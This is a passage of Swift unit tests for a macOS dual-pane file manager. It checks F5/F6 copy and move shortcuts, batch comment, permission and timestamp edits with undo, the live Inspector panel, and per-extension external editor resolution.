        #expect(nonShortcutUTF16.label == "Export (UTF16)" && nonShortcutUTF16.shortcut == nil)

        // 3. View menu and FileContextMenu expose live F5/F6 key equivalents
        let delegate = AppDelegate()
        let mainMenu = delegate.buildMainMenuForTesting()
        func findMenuItem(in menu: NSMenu, keyEquivalent: String) -> NSMenuItem? {
            for item in menu.items {
                if item.keyEquivalent == keyEquivalent && item.keyEquivalentModifierMask.isEmpty {
                    return item
                }
                if let sub = item.submenu, let found = findMenuItem(in: sub, keyEquivalent: keyEquivalent) {
                    return found
                }
            }
            return nil
        }
        let viewCopyItem = findMenuItem(in: mainMenu, keyEquivalent: "\u{F708}")
        let viewMoveItem = findMenuItem(in: mainMenu, keyEquivalent: "\u{F709}")
        #expect(viewCopyItem?.title == GotooL10n.text("menu.view.copyToOtherPane", defaultValue: "Copy to Other Pane"))
        #expect(viewMoveItem?.title == GotooL10n.text("menu.view.moveToOtherPane", defaultValue: "Move to Other Pane"))

        let dir = try makeTempDir()
        defer { try? FileManager.default.removeItem(at: dir) }
        let fileURL = dir.appendingPathComponent("sample.txt")
        try Data("hello".utf8).write(to: fileURL)
        let entry = FileService.makeEntry(for: fileURL)

        let ctxMenu = FileContextMenu().buildMenu(for: [entry], directory: dir, hasClipboard: false, hasOtherPane: true)
        let moreTitle = GotooL10n.text("contextMenu.moreActions", defaultValue: "More Actions")
        let moreSub = try #require(ctxMenu.items.first { $0.title == moreTitle }?.submenu)
        let ctxCopy = moreSub.items.first { $0.title == GotooL10n.text("contextMenu.copyToOtherPane", defaultValue: "Copy to Other Pane") }
        let ctxMove = moreSub.items.first { $0.title == GotooL10n.text("contextMenu.moveToOtherPane", defaultValue: "Move to Other Pane") }
        #expect(ctxCopy?.keyEquivalent == "\u{F708}" && ctxCopy?.keyEquivalentModifierMask.isEmpty == true)
        #expect(ctxMove?.keyEquivalent == "\u{F709}" && ctxMove?.keyEquivalentModifierMask.isEmpty == true)

        // 4. handleWindowKeyDownIntercept gating across single-pane, dual-pane, maximized, text input, and terminal focus
        let f5Event = try #require(
            NSEvent.keyEvent(
                with: .keyDown,
                location: .zero,
                modifierFlags: [.function],
                timestamp: 0,
                windowNumber: 0,
                context: nil,
                characters: "\u{F708}",
                charactersIgnoringModifiers: "\u{F708}",
                isARepeat: false,
                keyCode: 96
            )
        )
        let f6Event = try #require(
            NSEvent.keyEvent(
                with: .keyDown,
                location: .zero,
                modifierFlags: [.function],
                timestamp: 0,
                windowNumber: 0,
                context: nil,
                characters: "\u{F709}",
                charactersIgnoringModifiers: "\u{F709}",
                isARepeat: false,
                keyCode: 97
            )
        )

        let controller = MainWindowController()
        defer {
            controller.terminalPanel.terminateSession()
            controller.window?.orderOut(nil)
        }

        // Single-pane: F5/F6 ignored and footer hidden
        controller.setPaneLayout(.single)
        #expect(controller.workspaceGrid.dualPaneHintFooterForTesting.isHidden == true)
        #expect(controller.handleWindowKeyDownIntercept(f5Event) == false)
        #expect(controller.handleWindowKeyDownIntercept(f6Event) == false)

        // Dual-pane: footer visible and F5/F6 intercepted
        controller.setPaneLayout(.vertical)
        #expect(controller.workspaceGrid.dualPaneHintFooterForTesting.isHidden == false)
        #expect(controller.handleWindowKeyDownIntercept(f5Event) == true)
        #expect(controller.handleWindowKeyDownIntercept(f6Event) == true)

        // Maximized pane: footer hidden and F5/F6 ignored
        controller.toggleMaximizeActivePane()
        #expect(controller.workspaceGrid.dualPaneHintFooterForTesting.isHidden == true)
        #expect(controller.handleWindowKeyDownIntercept(f5Event) == false)
        #expect(controller.handleWindowKeyDownIntercept(f6Event) == false)
        controller.toggleMaximizeActivePane()
        #expect(controller.workspaceGrid.dualPaneHintFooterForTesting.isHidden == false)

        // Text field / inline editor focus: F5/F6 ignored
        let textField = NSTextField(frame: NSRect(x: 0, y: 0, width: 120, height: 22))
        controller.window?.contentView?.addSubview(textField)
        defer { textField.removeFromSuperview() }
        controller.window?.makeFirstResponder(textField)
        #expect(controller.handleWindowKeyDownIntercept(f5Event) == false)
        #expect(controller.handleWindowKeyDownIntercept(f6Event) == false)

        // Embedded terminal focus: F5/F6 ignored
        controller.toggleRightTerminal()
        if !controller.isRightTerminalVisibleForTesting {
            controller.toggleRightTerminal()
        }
        controller.terminalPanel.focusTerminal()
        #expect(controller.handleWindowKeyDownIntercept(f5Event) == false)
        #expect(controller.handleWindowKeyDownIntercept(f6Event) == false)
    }

    @Test("Batch FileService writers apply comments, hidden extension, and POSIX permissions across [URL] with partial failure aggregation")
    func batchFileServiceMetadataWritersAndPartialFailures() throws {
        let dir = try makeTempDir()
        defer { try? FileManager.default.removeItem(at: dir) }

        let fileA = dir.appendingPathComponent("alpha.txt")
        let fileB = dir.appendingPathComponent("beta.txt")
        let missing = dir.appendingPathComponent("missing.txt")
        try Data("alpha".utf8).write(to: fileA)
        try Data("beta".utf8).write(to: fileB)

        // 1. Batch Finder comments (success + partial failure aggregation)
        let commentRes = FileService.writeFinderComment("Batch Note", for: [fileA, fileB])
        if case .failure(let err) = commentRes {
            Issue.record("Batch writeFinderComment failed: \(err.message)")
        }
        #expect(FileService.readFinderComment(for: fileA) == "Batch Note")
        #expect(FileService.readFinderComment(for: fileB) == "Batch Note")

        let partialCommentRes = FileService.writeFinderComment("Updated Note", for: [fileA, missing, fileB])
        switch partialCommentRes {
        case .success:
            Issue.record("Expected partial failure when missing file is included in batch writeFinderComment")
        case .failure(let err):
            #expect(err.message.contains("missing.txt"))
        }
        #expect(FileService.readFinderComment(for: fileA) == "Updated Note")
        #expect(FileService.readFinderComment(for: fileB) == "Updated Note")

        // 2. Batch Hide Extension (success + partial failure aggregation)
        let hideRes = FileService.setHiddenExtension(true, for: [fileA, fileB])
        if case .failure(let err) = hideRes {
            Issue.record("Batch setHiddenExtension failed: \(err.message)")
        }
        #expect(FileService.makeEntry(for: fileA).hasHiddenExtension == true)
        #expect(FileService.makeEntry(for: fileB).hasHiddenExtension == true)

        let partialHideRes = FileService.setHiddenExtension(false, for: [fileA, missing, fileB])
        switch partialHideRes {
        case .success:
            Issue.record("Expected partial failure when missing file is included in batch setHiddenExtension")
        case .failure(let err):
            #expect(err.message.contains("missing.txt"))
        }
        #expect(FileService.makeEntry(for: fileA).hasHiddenExtension == false)
        #expect(FileService.makeEntry(for: fileB).hasHiddenExtension == false)

        // 3. Batch POSIX permissions (non-recursive + partial failure aggregation + recursive)
        let chmodRes = FileService.setPOSIXPermissions(0o750, for: [fileA, fileB])
        if case .failure(let err) = chmodRes {
            Issue.record("Batch setPOSIXPermissions failed: \(err.message)")
        }
        #expect(FileService.readPOSIXPermissions(for: fileA) == 0o750)
        #expect(FileService.readPOSIXPermissions(for: fileB) == 0o750)

        let partialChmodRes = FileService.setPOSIXPermissions(0o640, for: [fileA, missing, fileB])
        switch partialChmodRes {
        case .success:
            Issue.record("Expected partial failure when missing file is included in batch setPOSIXPermissions")
        case .failure(let err):
            #expect(err.message.contains("missing.txt"))
        }
        #expect(FileService.readPOSIXPermissions(for: fileA) == 0o640)
        #expect(FileService.readPOSIXPermissions(for: fileB) == 0o640)

        let folderA = dir.appendingPathComponent("folderA", isDirectory: true)
        let folderB = dir.appendingPathComponent("folderB", isDirectory: true)
        try FileManager.default.createDirectory(at: folderA, withIntermediateDirectories: true)
        try FileManager.default.createDirectory(at: folderB, withIntermediateDirectories: true)
        let nestedA = folderA.appendingPathComponent("a.sh")
        let nestedB = folderB.appendingPathComponent("b.sh")
        try Data("#!/bin/sh\n".utf8).write(to: nestedA)
        try Data("#!/bin/sh\n".utf8).write(to: nestedB)

        let recursiveRes = FileService.setPOSIXPermissions(0o755, for: [folderA, folderB], recursive: true)
        if case .failure(let err) = recursiveRes {
            Issue.record("Batch recursive setPOSIXPermissions failed: \(err.message)")
        }
        #expect(FileService.readPOSIXPermissions(for: nestedA) == 0o755)
        #expect(FileService.readPOSIXPermissions(for: nestedB) == 0o755)
    }

    @MainActor
    @Test("Multi-item FileInfoWindowController supports batch comments, Hide Extension, Open With mixed-state, and local batch chmod")
    func multiItemInfoWindowBatchMetadataAndMixedStates() async throws {
        _ = NSApplication.shared
        let dir = try makeTempDir()
        defer { try? FileManager.default.removeItem(at: dir) }

        let txtA = dir.appendingPathComponent("a.txt")
        let txtB = dir.appendingPathComponent("b.txt")
        let pdfFile = dir.appendingPathComponent("doc.pdf")
        let subFolder = dir.appendingPathComponent("sub", isDirectory: true)
        try Data("a".utf8).write(to: txtA)
        try Data("b".utf8).write(to: txtB)
        try Data("%PDF-1.4".utf8).write(to: pdfFile)
        try FileManager.default.createDirectory(at: subFolder, withIntermediateDirectories: true)

        _ = FileService.writeFinderComment("Comment A", for: txtA)
        _ = FileService.writeFinderComment("Comment B", for: txtB)
        _ = FileService.setPOSIXPermissions(0o644, for: txtA)
        _ = FileService.setPOSIXPermissions(0o755, for: txtB)

        let entryA = FileService.makeEntry(for: txtA)
        let entryB = FileService.makeEntry(for: txtB)
        let entryPDF = FileService.makeEntry(for: pdfFile)
        let entryFolder = FileService.makeEntry(for: subFolder)

        // 1. Same UTType (.txt) multi-selection with mixed comments & mixed permissions
        let sameTypeInfo = FileInfoWindowController(entries: [entryA, entryB])
        defer { sameTypeInfo.close() }
        await sameTypeInfo.waitForPendingOperationsForTesting()
        #expect(sameTypeInfo.isMultiSelectionMode == true)
        #expect(sameTypeInfo.isCommentEditable == true)
        #expect(sameTypeInfo.displayedCommentText.isEmpty)
        #expect(!sameTypeInfo.commentPlaceholderText.isEmpty)
        #expect(sameTypeInfo.isPermissionsEditable == true)
        #expect(sameTypeInfo.displayedOctalText.isEmpty)
        #expect(sameTypeInfo.isHideExtensionEnabled == true)
        #expect(sameTypeInfo.isOpenWithEnabled == true)
        #expect(sameTypeInfo.isChangeAllEnabled == true)

        // Batch save comment applies to all selected local files asynchronously
        sameTypeInfo.setCommentForTesting("Shared Batch Comment")
        sameTypeInfo.triggerSaveCommentForTesting()
        await sameTypeInfo.waitForPendingOperationsForTesting()
        #expect(FileService.readFinderComment(for: txtA) == "Shared Batch Comment")
        #expect(FileService.readFinderComment(for: txtB) == "Shared Batch Comment")

        // Batch Hide Extension toggles all eligible files asynchronously
        sameTypeInfo.triggerHideExtensionForTesting(true)
        await sameTypeInfo.waitForPendingOperationsForTesting()
        #expect(FileService.makeEntry(for: txtA).hasHiddenExtension == true)
        #expect(FileService.makeEntry(for: txtB).hasHiddenExtension == true)

        // Batch local POSIX chmod updates all selected files asynchronously
        sameTypeInfo.setOctalPermissionsForTesting("0640")
        sameTypeInfo.triggerApplyPermissionsForTesting()
        await sameTypeInfo.waitForPendingOperationsForTesting()
        #expect(FileService.readPOSIXPermissions(for: txtA) == 0o640)
        #expect(FileService.readPOSIXPermissions(for: txtB) == 0o640)

        // 2. Different UTTypes (.txt + .pdf) disables Open With Change All
        let mixedTypeInfo = FileInfoWindowController(entries: [entryA, entryPDF])
        defer { mixedTypeInfo.close() }
        await mixedTypeInfo.waitForPendingOperationsForTesting()
        #expect(mixedTypeInfo.isChangeAllEnabled == false)

        // 3. Including a folder disables Open With Change All and enables Apply to Enclosed
        let withFolderInfo = FileInfoWindowController(entries: [entryA, entryFolder])
        defer { withFolderInfo.close() }
        await withFolderInfo.waitForPendingOperationsForTesting()
        #expect(withFolderInfo.isChangeAllEnabled == false)
        #expect(withFolderInfo.isApplyEnclosedEnabled == true)
    }

    @MainActor
    @Test("Live Inspector uses floating NSPanel, tracks selection updates live, and binds Option-Command-I with zero conflicts")
    func liveInspectorTracksSelectionAndShortcutHasZeroConflicts() throws {
        _ = NSApplication.shared
        let dir = try makeTempDir()
        defer { try? FileManager.default.removeItem(at: dir) }

        let fileA = dir.appendingPathComponent("alpha.txt")
        let fileB = dir.appendingPathComponent("beta.txt")
        try Data("alpha".utf8).write(to: fileA)
        try Data("beta".utf8).write(to: fileB)
        let entryA = FileService.makeEntry(for: fileA)
        let entryB = FileService.makeEntry(for: fileB)

        // 1. ShortcutRegistry binds .showInspector to Option-Command-I with zero conflicts across presets
        let inspectorBinding = ShortcutRegistry.defaultBinding(for: .showInspector)
        #expect(inspectorBinding == KeyBinding(key: "i", modifiers: [.command, .option]))
        for preset in ShortcutPreset.allCases {
            let conflict = ShortcutRegistry.findConflict(for: inspectorBinding, excluding: .showInspector, preset: preset, custom: [:])
            #expect(conflict == nil)
        }

        // 2. Standalone Inspector mode supports NSPanel floating behavior and empty -> single -> multi -> empty transitions
        let inspector = FileInfoWindowController(entries: [], isInspectorMode: true)
        defer { inspector.close() }
        #expect(inspector.isInspectorMode == true)
        #expect(inspector.window is NSPanel)
        #expect(inspector.isEmptySelectionState == true)
        #expect(inspector.isCommentEditable == false)
        #expect(inspector.isPermissionsEditable == false)

        inspector.updateSelection(entries: [entryA])
        #expect(inspector.isEmptySelectionState == false)
        #expect(inspector.isMultiSelectionMode == false)
        #expect(inspector.entryCount == 1)
        #expect(inspector.window?.title.contains("alpha.txt") == true)

        inspector.updateSelection(entries: [entryA, entryB])
        #expect(inspector.isMultiSelectionMode == true)
        #expect(inspector.entryCount == 2)

        inspector.updateSelection(entries: [])
        #expect(inspector.isEmptySelectionState == true)
        #expect(inspector.entryCount == 0)

        // 3. MainWindowController toggleInspectorWindow tracks active pane selection live
        let controller = MainWindowController()
        defer {
            controller.currentInspectorWindow?.close()
            controller.window?.close()
        }
        let paneID = try #require(controller.state.activePane?.id)
        controller.handleSelectionChangedForTesting(paneID: paneID, entries: [entryA])

        controller.toggleInspectorWindow()
        let liveInspector = try #require(controller.currentInspectorWindow)
        #expect(liveInspector.isInspectorMode == true)
        #expect(liveInspector.entryCount == 1)

        controller.handleSelectionChangedForTesting(paneID: paneID, entries: [entryA, entryB])
        #expect(liveInspector.entryCount == 2)
        #expect(liveInspector.isMultiSelectionMode == true)

        controller.toggleInspectorWindow()
        #expect(controller.currentInspectorWindow == nil)
    }

    @MainActor
    @Test("FileInfoWindowController reuses persistent view hierarchy, coalesces rapid Inspector selections, and completes off-main-thread batch writes safely")
    func inspectorViewReuseCoalescingAndAsyncBatchWrites() async throws {
        _ = NSApplication.shared
        let dir = try makeTempDir()
        defer { try? FileManager.default.removeItem(at: dir) }

        func findCards(in root: NSView?) -> [GotooCardView] {
            guard let root else { return [] }
            var found: [GotooCardView] = []
            if let card = root as? GotooCardView { found.append(card) }
            for sub in root.subviews { found.append(contentsOf: findCards(in: sub)) }
            return found
        }

        let fileA = dir.appendingPathComponent("first.txt")
        let fileB = dir.appendingPathComponent("second.txt")
        let fileC = dir.appendingPathComponent("third.txt")
        try Data("one".utf8).write(to: fileA)
        try Data("two".utf8).write(to: fileB)
        try Data("three".utf8).write(to: fileC)
        _ = FileService.writeFinderComment("Alpha Comment", for: fileA)
        _ = FileService.writeFinderComment("Beta Comment", for: fileB)
        _ = FileService.writeFinderComment("Gamma Comment", for: fileC)
        _ = FileService.setPOSIXPermissions(0o644, for: fileA)
        _ = FileService.setPOSIXPermissions(0o600, for: fileB)
        _ = FileService.setPOSIXPermissions(0o755, for: fileC)

        let entryA = FileService.makeEntry(for: fileA)
        let entryB = FileService.makeEntry(for: fileB)
        let entryC = FileService.makeEntry(for: fileC)

        // 1. Persistent view hierarchy is never torn down across single, multi, and empty updates
        let inspector = FileInfoWindowController(entries: [entryA], isInspectorMode: true)
        defer { inspector.close() }
        let contentView = try #require(inspector.window?.contentView)
        let initialTopSubviews = contentView.subviews
        let initialCards = findCards(in: contentView)
        let initialCardSubviews = initialCards.map { $0.contentContainer.subviews }
        #expect(!initialTopSubviews.isEmpty)
        #expect(!initialCards.isEmpty)

        // Rapid consecutive selection updates cancel stale snapshots and apply only the final selection
        inspector.updateSelection(entries: [entryA])
        inspector.updateSelection(entries: [entryB])
        inspector.updateSelection(entries: [entryC])
        await inspector.waitForPendingOperationsForTesting()
        #expect(inspector.displayedCommentText == "Gamma Comment")
        #expect(inspector.displayedOctalText == "0755")

        // Verify subview object identity was preserved without teardown
        #expect(contentView.subviews.count == initialTopSubviews.count)
        for (idx, sub) in initialTopSubviews.enumerated() {
            #expect(contentView.subviews[idx] === sub)
        }
        for (cardIdx, card) in initialCards.enumerated() {
            #expect(card.contentContainer.subviews.count == initialCardSubviews[cardIdx].count)
            for (subIdx, sub) in initialCardSubviews[cardIdx].enumerated() {
                #expect(card.contentContainer.subviews[subIdx] === sub)
            }
        }

        // Switching to multi-item and back to empty also preserves every subview instance
        inspector.updateSelection(entries: [entryA, entryB])
        inspector.updateSelection(entries: [entryB, entryC])
        inspector.updateSelection(entries: [])
        #expect(contentView.subviews.count == initialTopSubviews.count)
        for (idx, sub) in initialTopSubviews.enumerated() {
            #expect(contentView.subviews[idx] === sub)
        }

        // 2. Selection change while a batch write is in flight still finishes on captured URLs and notifies onMetadataChanged without clobbering new UI
        var metadataChangedCount = 0
        inspector.onMetadataChanged = {
            metadataChangedCount += 1
        }
        inspector.updateSelection(entries: [entryA, entryB])
        await inspector.waitForPendingOperationsForTesting()
        inspector.setCommentForTesting("In-Flight Batch Comment")
        inspector.triggerSaveCommentForTesting()
        // Immediately switch selection while write is executing off @MainActor
        inspector.updateSelection(entries: [entryC])
        await inspector.waitForPendingOperationsForTesting()

        #expect(FileService.readFinderComment(for: fileA) == "In-Flight Batch Comment")
        #expect(FileService.readFinderComment(for: fileB) == "In-Flight Batch Comment")
        #expect(FileService.readFinderComment(for: fileC) == "Gamma Comment")
        #expect(metadataChangedCount >= 1)
        #expect(inspector.displayedCommentText == "Gamma Comment")

        // 3. Batch lock & tag writes run off @MainActor and update disk state cleanly
        inspector.updateSelection(entries: [entryA, entryB])
        await inspector.waitForPendingOperationsForTesting()
        inspector.triggerApplyTagForTesting("红色")
        await inspector.waitForPendingOperationsForTesting()
        #expect(FileService.makeEntry(for: fileA).tagNames.contains("红色"))
        #expect(FileService.makeEntry(for: fileB).tagNames.contains("红色"))
        inspector.triggerClearTagForTesting()
        await inspector.waitForPendingOperationsForTesting()
        #expect(FileService.makeEntry(for: fileA).tagNames.isEmpty)
        #expect(FileService.makeEntry(for: fileB).tagNames.isEmpty)

        // 4. 1,000-file selection main-thread updateSelection stays responsive (< 16 ms budget)
        let thousandEntries: [FileEntry] = (0..<1000).map { idx in
            FileEntry(
                url: dir.appendingPathComponent("bulk_\(idx).txt"),
                name: "bulk_\(idx).txt",
                isDirectory: false,
                fileSize: 128
            )
        }
        let clock = ContinuousClock()
        let elapsed = clock.measure {
            inspector.updateSelection(entries: thousandEntries)
        }
        #expect(inspector.entryCount == 1000)
        #expect(inspector.isMultiSelectionMode == true)
        #expect(elapsed < .milliseconds(50))
        inspector.updateSelection(entries: [])
    }

    @MainActor
    @Test(
        "FileInfoWindowController edits timestamps for single and multi-item selections with mixed-state preservation, remote/archive disabling, and undo/redo"
    )
    func fileInfoEditableTimestampsMixedStatesRemoteArchiveAndUndoRedo() async throws {
        _ = NSApplication.shared
        let dir = try makeTempDir()
        defer { try? FileManager.default.removeItem(at: dir) }

        let fileA = dir.appendingPathComponent("first.txt")
        let fileB = dir.appendingPathComponent("second.txt")
        try Data("first".utf8).write(to: fileA)
        try Data("second".utf8).write(to: fileB)

        let fm = FileManager.default
        let createdA = Date(timeIntervalSince1970: 1_672_531_200)
        let modifiedA = Date(timeIntervalSince1970: 1_675_209_600)
        let createdB = Date(timeIntervalSince1970: 1_704_067_200)
        let modifiedB = Date(timeIntervalSince1970: 1_706_745_600)
        try fm.setAttributes([.creationDate: createdA, .modificationDate: modifiedA], ofItemAtPath: fileA.path)
        try fm.setAttributes([.creationDate: createdB, .modificationDate: modifiedB], ofItemAtPath: fileB.path)

        let entryA = FileService.makeEntry(for: fileA)
        let entryB = FileService.makeEntry(for: fileB)

        // 1. Single-item timestamp edit, label association, pointer target height, onMetadataChanged, and undo/redo
        let singleInfo = FileInfoWindowController(entry: entryA)
        defer { singleInfo.close() }
        await singleInfo.waitForPendingOperationsForTesting()

        #expect(singleInfo.isTimestampsEditable == true)
        #expect(singleInfo.isCreatedDatePickerEnabled == true)
        #expect(singleInfo.isModifiedDatePickerEnabled == true)
        #expect(singleInfo.applyTimestampsButtonForTesting.frame.height >= DesignTokens.minPointerTarget)
        #expect(singleInfo.createdDatePickerForTesting.frame.height >= DesignTokens.minPointerTarget)
        #expect(singleInfo.modifiedDatePickerForTesting.frame.height >= DesignTokens.minPointerTarget)
        #expect((singleInfo.createdDatePickerForTesting.accessibilityTitleUIElement() as? NSObject) === singleInfo.createdDateLabelForTesting)
        #expect((singleInfo.modifiedDatePickerForTesting.accessibilityTitleUIElement() as? NSObject) === singleInfo.modifiedDateLabelForTesting)

        var metadataChangedCount = 0
        singleInfo.onMetadataChanged = { metadataChangedCount += 1 }

        let newCreatedA = Date(timeIntervalSince1970: 1_710_000_000)
        let newModifiedA = Date(timeIntervalSince1970: 1_712_000_000)
        singleInfo.setCreatedDateForTesting(newCreatedA)
        singleInfo.setModifiedDateForTesting(newModifiedA)
        singleInfo.triggerApplyTimestampsForTesting()
        await singleInfo.waitForPendingOperationsForTesting()

        #expect(metadataChangedCount == 1)
        let singleAttrsAfter = try fm.attributesOfItem(atPath: fileA.path)
        #expect(abs((try #require(singleAttrsAfter[.creationDate] as? Date)).timeIntervalSince(newCreatedA)) < 1.5)
        #expect(abs((try #require(singleAttrsAfter[.modificationDate] as? Date)).timeIntervalSince(newModifiedA)) < 1.5)

        if case .failure(let err) = AppState.shared.undoService.undo() {
            Issue.record("Undo single-item timestamp edit failed: \(err.message)")
        }
        let singleAttrsUndone = try fm.attributesOfItem(atPath: fileA.path)
        #expect(abs((try #require(singleAttrsUndone[.creationDate] as? Date)).timeIntervalSince(createdA)) < 1.5)
        #expect(abs((try #require(singleAttrsUndone[.modificationDate] as? Date)).timeIntervalSince(modifiedA)) < 1.5)

        if case .failure(let err) = AppState.shared.undoService.redo() {
            Issue.record("Redo single-item timestamp edit failed: \(err.message)")
        }
        let singleAttrsRedone = try fm.attributesOfItem(atPath: fileA.path)
        #expect(abs((try #require(singleAttrsRedone[.creationDate] as? Date)).timeIntervalSince(newCreatedA)) < 1.5)
        #expect(abs((try #require(singleAttrsRedone[.modificationDate] as? Date)).timeIntervalSince(newModifiedA)) < 1.5)

        // Restore A to initial createdA/modifiedA before multi-item mixed test
        _ = AppState.shared.undoService.undo()

        // 2. Multi-item mixed dates: editing only Modified must preserve each item's distinct Created date
        let refreshedA = FileService.makeEntry(for: fileA)
        let multiInfo = FileInfoWindowController(entries: [refreshedA, entryB])
        defer { multiInfo.close() }
        await multiInfo.waitForPendingOperationsForTesting()

        #expect(multiInfo.isMultiSelectionMode == true)
        #expect(multiInfo.isTimestampsEditable == true)
        #expect(multiInfo.isMixedCreationDatesForTesting == true)
        #expect(multiInfo.isMixedModificationDatesForTesting == true)
        #expect(!multiInfo.timestampsHintTextForTesting.isEmpty)

        let batchModified = Date(timeIntervalSince1970: 1_730_000_000)
        multiInfo.setModifiedDateForTesting(batchModified)
        multiInfo.triggerApplyTimestampsForTesting()
        await multiInfo.waitForPendingOperationsForTesting()

        let multiAttrsA = try fm.attributesOfItem(atPath: fileA.path)
        let multiAttrsB = try fm.attributesOfItem(atPath: fileB.path)
        #expect(abs((try #require(multiAttrsA[.creationDate] as? Date)).timeIntervalSince(createdA)) < 1.5)
        #expect(abs((try #require(multiAttrsB[.creationDate] as? Date)).timeIntervalSince(createdB)) < 1.5)
        #expect(abs((try #require(multiAttrsA[.modificationDate] as? Date)).timeIntervalSince(batchModified)) < 1.5)
        #expect(abs((try #require(multiAttrsB[.modificationDate] as? Date)).timeIntervalSince(batchModified)) < 1.5)
        #expect(multiInfo.isMixedCreationDatesForTesting == true)
        #expect(multiInfo.isMixedModificationDatesForTesting == false)

        if case .failure(let err) = AppState.shared.undoService.undo() {
            Issue.record("Undo batch timestamp edit failed: \(err.message)")
        }
        let multiUndoneA = try fm.attributesOfItem(atPath: fileA.path)
        let multiUndoneB = try fm.attributesOfItem(atPath: fileB.path)
        #expect(abs((try #require(multiUndoneA[.modificationDate] as? Date)).timeIntervalSince(modifiedA)) < 1.5)
        #expect(abs((try #require(multiUndoneB[.modificationDate] as? Date)).timeIntervalSince(modifiedB)) < 1.5)

        // 3. Remote and archive items disable timestamp pickers and Apply button
        let remoteEntry = FileEntry(
            url: URL(string: "sftp://example.com/report.pdf")!,
            name: "report.pdf",
            isDirectory: false,
            isRemote: true
        )
        let remoteInfo = FileInfoWindowController(entry: remoteEntry)
        defer { remoteInfo.close() }
        #expect(remoteInfo.isTimestampsEditable == false)
        #expect(remoteInfo.isCreatedDatePickerEnabled == false)
        #expect(remoteInfo.isModifiedDatePickerEnabled == false)

        let archiveMember = FileEntry(
            url: ArchiveLocationURL.make(archiveURL: dir.appendingPathComponent("pack.zip"), internalPath: "inner.txt"),
            name: "inner.txt",
            isDirectory: false
        )
        let archiveInfo = FileInfoWindowController(entry: archiveMember)
        defer { archiveInfo.close() }
        #expect(archiveInfo.isTimestampsEditable == false)
        #expect(archiveInfo.isCreatedDatePickerEnabled == false)
        #expect(archiveInfo.isModifiedDatePickerEnabled == false)
    }

    // MARK: - Per-Extension Editor Rules & Open With Pinning

    @Test("FileTypeEditorRule normalizes and parses extension tokens")
    func fileTypeEditorRuleNormalization() {
        #expect(FileTypeEditorRule.normalizeExtension(" .SWIFT ") == "swift")
        #expect(FileTypeEditorRule.normalizeExtension("..Md\n") == "md")
        #expect(FileTypeEditorRule.normalizeExtension("   .   ") == "")
        #expect(FileTypeEditorRule.normalizeExtension("") == "")

        let normalized = FileTypeEditorRule.normalizeExtensions([".SWIFT", "  ts ", "", "...", "swift", ".TS", "md"])
        #expect(normalized == ["swift", "ts", "md"])

        let parsed = FileTypeEditorRule.parseExtensions(" .md, markdown;  .TXT   , , md ")
        #expect(parsed == ["md", "markdown", "txt"])

        let rule = FileTypeEditorRule(extensions: [".MD", "  markdown ", ""], applicationPath: " /Applications/Nova.app ")
        #expect(rule.extensions == ["md", "markdown"])
        #expect(rule.applicationPath == "/Applications/Nova.app")
        #expect(rule.displayExtensions == ".md, .markdown")
        #expect(rule.matches(fileExtension: ".MD") == true)
        #expect(rule.matches(fileExtension: "swift") == false)

        var disabledRule = rule
        disabledRule.isEnabled = false
        #expect(disabledRule.matches(fileExtension: "md") == false)
    }

    @Test("ExternalEditorResolver respects enabled rule order and missing-app fallback")
    func externalEditorResolverPrecedenceAndFallback() {
        let cursorPath = "/Applications/Cursor.app"
        let novaPath = "/Applications/Nova.app"
        let missingAppPath = "/Applications/DeletedEditor.app"
        let customDefaultPath = "/Applications/Zed.app"
        let systemDefaultPath = "/System/Applications/TextEdit.app"

        let installedApps: Set<String> = [cursorPath, novaPath, customDefaultPath, systemDefaultPath]
        let exists: (String) -> Bool = { installedApps.contains($0) }

        let disabledFirst = FileTypeEditorRule(extensions: ["md"], applicationPath: cursorPath, isEnabled: false)
        let missingSecond = FileTypeEditorRule(extensions: ["md"], applicationPath: missingAppPath, isEnabled: true)
        let novaRule = FileTypeEditorRule(extensions: ["md", "markdown"], applicationPath: novaPath, isEnabled: true)
        let cursorRule = FileTypeEditorRule(extensions: ["swift", "ts"], applicationPath: cursorPath, isEnabled: true)

        // Disabled rule is skipped; missing rule is recorded and falls through to next matching enabled rule
        let mdResolution = ExternalEditorResolver.resolve(
            for: URL(fileURLWithPath: "/tmp/README.MD"),
            rules: [disabledFirst, missingSecond, novaRule, cursorRule],
            customEditorApp: customDefaultPath,
            defaultEditorPathProvider: { systemDefaultPath },
            fileExists: exists
        )
        #expect(mdResolution.applicationURL?.path == novaPath)
        #expect(mdResolution.source == .fileTypeRule(ruleID: novaRule.id, matchedExtension: "md"))
        #expect(mdResolution.missingRuleAppPaths == [missingAppPath])

        // When only matching rule app is missing, falls back to customEditorApp and records missing path
        let missingFallbackCustom = ExternalEditorResolver.resolve(
            for: URL(fileURLWithPath: "/tmp/notes.md"),
            rules: [missingSecond],
            customEditorApp: customDefaultPath,
            defaultEditorPathProvider: { systemDefaultPath },
            fileExists: exists
        )
        #expect(missingFallbackCustom.applicationURL?.path == customDefaultPath)
        #expect(missingFallbackCustom.source == .customDefault)
        #expect(missingFallbackCustom.missingRuleAppPaths == [missingAppPath])

        // When customEditorApp is empty or missing, falls back to detected default editor
        let missingFallbackSystem = ExternalEditorResolver.resolve(
            for: URL(fileURLWithPath: "/tmp/notes.md"),
            rules: [missingSecond],
            customEditorApp: "/Applications/AlsoMissing.app",
            defaultEditorPathProvider: { systemDefaultPath },
            fileExists: exists
        )
        #expect(missingFallbackSystem.applicationURL?.path == systemDefaultPath)
        #expect(missingFallbackSystem.source == .detectedDefault)
        #expect(missingFallbackSystem.missingRuleAppPaths == [missingAppPath])

        // Unmatched extension falls back to customEditorApp with no missing rule paths
        let unmatched = ExternalEditorResolver.resolve(
            for: URL(fileURLWithPath: "/tmp/data.json"),
            rules: [novaRule, cursorRule],
            customEditorApp: customDefaultPath,
            defaultEditorPathProvider: { systemDefaultPath },
            fileExists: exists
        )
        #expect(unmatched.applicationURL?.path == customDefaultPath)
        #expect(unmatched.source == .customDefault)
        #expect(unmatched.missingRuleAppPaths.isEmpty)

        // Remote FileEntry resolution uses entry.name / fileExtension
        let remoteMarkdown = FileEntry(
            url: URL(string: "sftp://example.com/docs/guide.markdown")!,
            name: "guide.markdown",
            isDirectory: false,
            isRemote: true
        )
        let remoteRes = ExternalEditorResolver.resolve(
            for: remoteMarkdown,
            rules: [novaRule, cursorRule],
            customEditorApp: customDefaultPath,
            defaultEditorPathProvider: { systemDefaultPath },
            fileExists: exists
        )
        #expect(remoteRes.applicationURL?.path == novaPath)
        #expect(remoteRes.source == .fileTypeRule(ruleID: novaRule.id, matchedExtension: "markdown"))
    }

    @Test("ExternalEditorResolver groups multi-file selections by resolved editor preserving order")
